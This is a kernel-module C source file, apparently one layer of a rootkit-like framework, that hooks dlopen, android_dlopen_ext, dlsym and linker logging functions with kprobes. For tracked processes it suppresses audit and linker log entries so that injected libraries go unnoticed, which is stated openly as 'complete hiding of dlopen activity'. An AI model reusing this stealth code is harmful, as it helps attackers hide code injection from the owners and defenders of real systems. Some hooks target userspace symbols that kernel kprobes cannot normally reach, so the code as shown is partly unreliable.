// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 5: dlopen Hiding
 * 
 * CRITICAL LAYER - dlopen audit trail and load window reveal injection.
 * Complete hiding of dlopen activity required.
 */

#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/string.h>
#include "singularity_core.h"

// ============================================================================
// dlopen Load Window Tracking
// ============================================================================

static bool g_dlopen_window_active;
static int (*orig_dlopen_audit)(const char *path, int flags, void *handle);

static int dlopen_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *path = (const char *)PT_REGS_ARG0(regs);
	int flags = (int)PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(current->tgid) && path) {
		if (strstr(path, ".so")) {
			g_dlopen_window_active = true;
			sg_forensic_log(current->pid, "dlopen", "load_started", 0);
		}
	}
	return 0;
}

SG_POST_HANDLER(dlopen_post_handler)
{
	void *handle = (void *)regs->regs[0];

	if (sg_entry_find_pid_any(current->tgid)) {
		g_dlopen_window_active = false;
		sg_forensic_log(current->pid, "dlopen", "load_finished", (long)handle);
	}
	SG_POST_DONE;
}

static int audit_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dlopen_audit", "suppressed", 0);
		return 1;
	}
	return 0;
}

// ============================================================================
// android_dlopen_ext Interception
// ============================================================================

static int android_dlopen_ext_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *path = (const char *)PT_REGS_ARG0(regs);
	int flags = (int)PT_REGS_ARG1(regs);
	void *extinfo = (void *)PT_REGS_ARG2(regs);

	if (sg_entry_find_pid_any(current->tgid) && path) {
		if (strstr(path, ".so")) {
			g_dlopen_window_active = true;
			sg_forensic_log(current->pid, "android_dlopen_ext", "load_started", 0);
		}
	}
	return 0;
}

SG_POST_HANDLER(android_dlopen_ext_post_handler)
{
	void *handle = (void *)regs->regs[0];

	if (sg_entry_find_pid_any(current->tgid)) {
		g_dlopen_window_active = false;
		sg_forensic_log(current->pid, "android_dlopen_ext", "load_finished", (long)handle);
	}
	SG_POST_DONE;
}

// ============================================================================
// dlopen/dlclose/dlsym Interception
// ============================================================================

static int dlclose_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	void *handle = (void *)PT_REGS_ARG0(regs);

	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dlclose", "unload", (long)handle);
	}
	return 0;
}

static int dlsym_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	void *handle = (void *)PT_REGS_ARG0(regs);
	const char *symbol = (const char *)PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(current->tgid) && symbol) {
		sg_forensic_log(current->pid, "dlsym", "symbol_lookup", 0);
	}
	return 0;
}

static int dladdr_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dladdr", "probed", 0);
	}
	return 0;
}

static int dl_iterate_phdr_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dl_iterate_phdr", "probed", 0);
	}
	return 0;
}

// ============================================================================
// Linker Audit Trail Suppression
// ============================================================================

static int linker_audit_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "linker_audit", "suppressed", 0);
		return 1;
	}
	return 0;
}

static int linker_log_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "linker_log", "suppressed", 0);
		return 1;
	}
	return 0;
}

// ============================================================================
// Kprobe Definitions
// ============================================================================

// ============================================================================
// Initialization
// ============================================================================

int l5_dlopen_init(void)
{
	g_dlopen_window_active = false;
	
	sg_install_hook("l5_dh_dlopen", SG_HOOK_KPROBE,
			"do_dlopen", dlopen_pre_handler, NULL);
	sg_install_hook("l5_dh_dlopen_audit", SG_HOOK_KPROBE,
			"audit_log_dlopen", audit_pre_handler, NULL);
	sg_install_hook("l5_dh_android_dlopen_ext", SG_HOOK_KPROBE,
			"android_dlopen_ext", android_dlopen_ext_pre_handler, NULL);
	sg_install_hook("l5_dh_dlclose", SG_HOOK_KPROBE,
			"dlclose", dlclose_pre_handler, NULL);
	sg_install_hook("l5_dh_dlsym", SG_HOOK_KPROBE,
			"dlsym", dlsym_pre_handler, NULL);
	sg_install_hook("l5_dh_dladdr", SG_HOOK_KPROBE,
			"dladdr", dladdr_pre_handler, NULL);
	sg_install_hook("l5_dh_dl_iterate_phdr", SG_HOOK_KPROBE,
			"dl_iterate_phdr", dl_iterate_phdr_pre_handler, NULL);
	sg_install_hook("l5_dh_linker_audit", SG_HOOK_KPROBE,
			"linker_audit_log", linker_audit_pre_handler, NULL);
	sg_install_hook("l5_dh_linker_log", SG_HOOK_KPROBE,
			"linker_log", linker_log_pre_handler, NULL);

	return 0;
}

void l5_dlopen_exit(void)
{
	sg_uninstall_hook("l5_dh_linker_log");
	sg_uninstall_hook("l5_dh_linker_audit");
	sg_uninstall_hook("l5_dh_dl_iterate_phdr");
	sg_uninstall_hook("l5_dh_dladdr");
	sg_uninstall_hook("l5_dh_dlsym");
	sg_uninstall_hook("l5_dh_dlclose");
	sg_uninstall_hook("l5_dh_android_dlopen_ext");
	sg_uninstall_hook("l5_dh_dlopen_audit");
	sg_uninstall_hook("l5_dh_dlopen");
}